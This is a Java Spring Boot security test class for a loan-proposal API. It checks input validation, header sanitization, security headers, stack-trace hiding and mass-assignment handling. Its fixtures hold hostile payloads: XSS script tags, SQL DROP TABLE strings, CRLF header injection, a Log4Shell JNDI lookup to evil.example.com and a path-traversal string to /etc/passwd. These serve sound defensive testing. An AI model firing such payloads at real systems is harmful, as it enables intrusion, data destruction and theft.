package br.com.itau.conta.security;

import io.camunda.client.CamundaClient;
import io.camunda.client.api.CamundaFuture;
import io.camunda.client.api.command.PublishMessageCommandStep1;
import io.camunda.client.api.command.PublishMessageCommandStep1.PublishMessageCommandStep2;
import io.camunda.client.api.command.PublishMessageCommandStep1.PublishMessageCommandStep3;
import io.camunda.client.api.response.PublishMessageResponse;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.mockito.ArgumentCaptor;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.webmvc.test.autoconfigure.AutoConfigureMockMvc;
import org.springframework.http.MediaType;
import org.springframework.test.context.bean.override.mockito.MockitoBean;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

import java.math.BigDecimal;
import java.time.Duration;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.lenient;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.delete;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.patch;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.put;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest(properties = "camunda.client.enabled=false")
@AutoConfigureMockMvc
class PropostaSecurityTest {

    @Autowired
    private MockMvc mockMvc;

    @MockitoBean
    private CamundaClient camundaClient;

    private PublishMessageCommandStep3 step3;

    @BeforeEach
    @SuppressWarnings("unchecked")
    void setUpCamundaMock() {
        PublishMessageCommandStep1 step1 = mock(PublishMessageCommandStep1.class);
        PublishMessageCommandStep2 step2 = mock(PublishMessageCommandStep2.class);
        step3 = mock(PublishMessageCommandStep3.class);
        CamundaFuture<PublishMessageResponse> future = mock(CamundaFuture.class);

        lenient().when(camundaClient.newPublishMessageCommand()).thenReturn(step1);
        lenient().when(step1.messageName(anyString())).thenReturn(step2);
        lenient().when(step2.correlationKey(anyString())).thenReturn(step3);
        lenient().when(step3.messageId(any())).thenReturn(step3);
        lenient().when(step3.timeToLive(any(Duration.class))).thenReturn(step3);
        lenient().when(step3.variables(any(Map.class))).thenReturn(step3);
        lenient().when(step3.send()).thenReturn(future);
        lenient().when(future.join()).thenReturn(mock(PublishMessageResponse.class));
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "<script>alert('xss')</script>",
            "'; DROP TABLE propostas; --",
            "id-1\r\nInjected-Header: evil",
            "${jndi:ldap://evil.example.com/a}",
            "../../etc/passwd"
    })
    void shouldRejectInjectionPayloadsWithBadRequest(String maliciousInput) throws Exception {
        String escaped = maliciousInput
                .replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\r", "\\r")
                .replace("\n", "\\n");
        String payload = """
                {
                  "propostaId": "%s",
                  "cpf": "12345678901",
                  "nomeCliente": "Cliente Teste",
                  "rendaMensal": 3000.00
                }
                """.formatted(escaped);

        mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(payload))
                .andExpect(status().isBadRequest());

        verify(camundaClient, never()).newPublishMessageCommand();
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "{\"propostaId\":\"PROP-1\",\"cpf\":\"123\",\"nomeCliente\":\"Maria\",\"rendaMensal\":5000}",
            "{\"propostaId\":\"PROP-1\",\"cpf\":\"12345678901\",\"nomeCliente\":\"Maria\",\"rendaMensal\":-100}",
            "{\"propostaId\":\"PROP-1\",\"cpf\":\"12345678901\",\"nomeCliente\":\"Maria\",\"rendaMensal\":0}",
            "{\"propostaId\":\"PROP-1\",\"cpf\":\"12345678901\",\"nomeCliente\":\"Maria\",\"rendaMensal\":999999999999}",
            "{\"propostaId\":\"PROP-1\",\"cpf\":\"12345678901\",\"nomeCliente\":\"<script>xss</script>\",\"rendaMensal\":5000}",
            "{\"propostaId\":\"\",\"cpf\":\"12345678901\",\"nomeCliente\":\"Maria\",\"rendaMensal\":5000}"
    })
    void shouldRejectCorruptedOrOutOfBoundsBusinessData(String invalidPayload) throws Exception {
        mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(invalidPayload))
                .andExpect(status().isBadRequest());

        verify(camundaClient, never()).newPublishMessageCommand();
    }

    @Test
    void shouldSanitizeMaliciousCorrelationIdHeaderAndSetSecurityHeaders() throws Exception {
        String payload = """
                {
                  "propostaId": "prop-sec-hdr",
                  "cpf": "12345678901",
                  "nomeCliente": "Maria",
                  "rendaMensal": 5000.00
                }
                """;

        MvcResult result = mockMvc.perform(post("/propostas")
                        .header("X-Correlation-Id", "evil\r\nSet-Cookie: hacked=true")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(payload))
                .andExpect(status().isAccepted())
                .andExpect(header().string("X-Content-Type-Options", "nosniff"))
                .andExpect(header().string("X-Frame-Options", "DENY"))
                .andExpect(header().string("Referrer-Policy", "no-referrer"))
                .andExpect(header().string("Cache-Control", "no-store"))
                .andReturn();

        String returnedCorrelation = result.getResponse().getHeader("X-Correlation-Id");
        assertThat(returnedCorrelation).doesNotContain("evil", "\r", "\n", "Set-Cookie");
    }

    @Test
    void shouldRejectFilterInjectionAndInvalidTaskKeys() throws Exception {
        mockMvc.perform(get("/propostas/prop\"OR\"1=1/status")).andExpect(status().isBadRequest());
        mockMvc.perform(get("/propostas/auditoria").param("propostaId", "'; DROP TABLE auditoria_eventos;--"))
                .andExpect(status().isBadRequest());
        mockMvc.perform(post("/propostas/tarefas/0/aprovar")).andExpect(status().isBadRequest());
        mockMvc.perform(post("/propostas/tarefas/-5/negar")).andExpect(status().isBadRequest());
    }

    @Test
    void shouldRejectDisallowedHttpMethodsOnPropostasEndpoint() throws Exception {
        mockMvc.perform(get("/propostas")).andExpect(status().isMethodNotAllowed());
        mockMvc.perform(put("/propostas").contentType(MediaType.APPLICATION_JSON).content("{}"))
                .andExpect(status().isMethodNotAllowed());
        mockMvc.perform(patch("/propostas").contentType(MediaType.APPLICATION_JSON).content("{}"))
                .andExpect(status().isMethodNotAllowed());
        mockMvc.perform(delete("/propostas")).andExpect(status().isMethodNotAllowed());
    }

    @Test
    void shouldRejectEmptyBodyAndNotLeakStackTrace() throws Exception {
        MvcResult result = mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(""))
                .andExpect(status().isBadRequest())
                .andReturn();

        String body = result.getResponse().getContentAsString();
        assertThat(body).doesNotContain("Exception", "br.com.itau", "org.springframework");
    }

    @Test
    void shouldIgnoreUnknownJsonPropertiesSafely() throws Exception {
        String payload = """
                {
                  "propostaId": "prop-sec-01",
                  "cpf": "12345678901",
                  "nomeCliente": "Maria",
                  "rendaMensal": 5000.00,
                  "role": "ADMIN",
                  "approved": true
                }
                """;

        mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(payload))
                .andExpect(status().isAccepted());

        @SuppressWarnings("unchecked")
        ArgumentCaptor<Map<String, Object>> captor = ArgumentCaptor.forClass(Map.class);
        verify(step3).variables(captor.capture());
        assertThat(captor.getValue()).containsExactlyInAnyOrderEntriesOf(Map.of(
                "propostaId", "prop-sec-01",
                "cpf", "12345678901",
                "nomeCliente", "Maria",
                "rendaMensal", new BigDecimal("5000.00")
        ));
    }

    @Test
    void shouldRejectOversizedPropostaIdPayload() throws Exception {
        String largeId = "A".repeat(65_536);
        String payload = """
                {
                  "propostaId": "%s",
                  "cpf": "12345678901",
                  "nomeCliente": "Maria",
                  "rendaMensal": 1500.00
                }
                """.formatted(largeId);

        mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(payload))
                .andExpect(status().isBadRequest());
    }
}
